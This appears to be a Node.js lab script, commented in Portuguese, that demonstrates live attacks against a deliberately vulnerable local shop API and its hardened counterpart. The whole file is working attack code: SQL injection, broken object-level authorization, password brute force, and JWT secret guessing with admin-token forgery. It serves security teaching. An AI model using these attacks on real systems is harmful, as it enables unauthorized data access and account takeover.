// ataca.js — ataques do lab, um de cada vez, pra mostrar ao vivo.
//
//   node scripts/ataca.js sqli            # ataca o VULNERAVEL (porta 3000)
//   node scripts/ataca.js sqli 3001       # tenta o mesmo no SEGURO  (porta 3001)
//
// Ataques: sqli | bola | bruta | jwt
const crypto = require("node:crypto");

const PORTA = process.argv[3] || "3000";
const API = `http://localhost:${PORTA}`;

// Faz login e devolve o token JWT (usado por vários ataques).
async function login(email, senha) {
  const r = await fetch(`${API}/auth/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email, senha }),
  });
  return (await r.json()).token;
}

// ─── SQL Injection (OWASP A03) ──────────────────────────────────────
// A busca concatena o parâmetro direto no SQL. Com  ' OR 1=1 --  o
// filtro vira sempre verdadeiro e a API devolve TODOS os produtos.
async function sqli() {
  // Baseline: uma busca normal filtra de verdade.
  const normal = await (await fetch(`${API}/produtos?nome=caneca`)).json();
  console.log(`busca normal "caneca"  ->  ${normal.length} produto(s)`);

  // Injeção: ' OR 1=1 -- torna a condição do WHERE sempre verdadeira.
  const payload = "' OR 1=1 --";
  const injetado = await (await fetch(`${API}/produtos?nome=${encodeURIComponent(payload)}`)).json();
  console.log(`busca com  ${payload}  ->  ${injetado.length} produto(s)`);
  console.table(injetado);
}

// ─── BOLA (API1:2023) ───────────────────────────────────────────────
// A API não confere se o pedido é do dono do token. Alice (dona do
// pedido 1) pede o pedido 5, que é do Bob — e no vulnerável consegue ler.
async function bola() {
  const token = await login("alice@loja.test", "alice123");
  for (const id of [1, 5]) {
    const r = await fetch(`${API}/pedidos/${id}`, {
      headers: { Authorization: `Bearer ${token}` },
    });
    const dono = id === 1 ? "próprio pedido da Alice" : "pedido do Bob";
    console.log(`\nGET /pedidos/${id}  (${dono})  ->  HTTP ${r.status}`);
    console.log(await r.json());
  }
}

// ─── Força bruta no login (API2:2023) ───────────────────────────────
// Sem limite de tentativas, dá pra testar uma lista de senhas comuns
// até acertar a do Bob.
async function bruta() {
  const senhas = ["senha", "bob123", "password", "qwerty", "12345678", "abc123", "123456", "admin"];
  let n = 0;
  for (const senha of senhas) {
    n++;
    const r = await fetch(`${API}/auth/login`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ email: "bob@loja.test", senha }),
    });
    console.log(`${n}ª tentativa — senha "${senha}"  ->  HTTP ${r.status}`);
    if (r.status === 200) return console.log(`\n>>> SENHA DESCOBERTA na ${n}ª tentativa: ${senha}`);
    if (r.status === 429) return console.log(`\n>>> bloqueado na ${n}ª tentativa (HTTP 429): login protegido contra força bruta`);
  }
  console.log("\nnenhuma senha funcionou");
}

// ─── JWT forjado (API2:2023) ────────────────────────────────────────
// O segredo do JWT é fraco e o token não expira. Descobrimos o segredo
// por tentativa, forjamos um token com role=admin e entramos no /admin.
async function jwt() {
  const token = await login("alice@loja.test", "alice123");
  const [header, payload, assinatura] = token.split(".");
  const dados = JSON.parse(Buffer.from(payload, "base64url"));
  console.log("token da Alice:", dados, dados.exp ? "" : "(sem expiração!)");

  const b64 = (o) => Buffer.from(JSON.stringify(o)).toString("base64url");
  const assina = (dados, seg) => crypto.createHmac("sha256", seg).update(dados).digest("base64url");

  const lista = ["secret", "123456", "senha", "jwt", "segredo", "changeme", "password", "admin", "segredo123"];
  const segredo = lista.find((s) => assina(`${header}.${payload}`, s) === assinatura);
  console.log(segredo ? `segredo descoberto: ${segredo}` : "segredo não descoberto (forte)");

  const corpo = `${b64({ alg: "HS256", typ: "JWT" })}.${b64({ id: dados.id, role: "admin" })}`;
  const forjado = `${corpo}.${assina(corpo, segredo ?? "nenhum")}`;
  const r = await fetch(`${API}/admin/usuarios`, { headers: { Authorization: `Bearer ${forjado}` } });
  console.log(`\nGET /admin/usuarios (token forjado de admin)  ->  HTTP ${r.status}`);
  console.log(await r.text());
}

const ataques = { sqli, bola, bruta, jwt };
const fn = ataques[process.argv[2]];
if (!fn) {
  console.log("uso: node scripts/ataca.js <sqli|bola|bruta|jwt> [porta]");
  console.log("  porta 3000 = vulnerável (padrão)   |   porta 3001 = seguro");
  process.exit(1);
}
console.log(`\n>>> ataque "${process.argv[2]}" contra ${API}\n`);
fn();
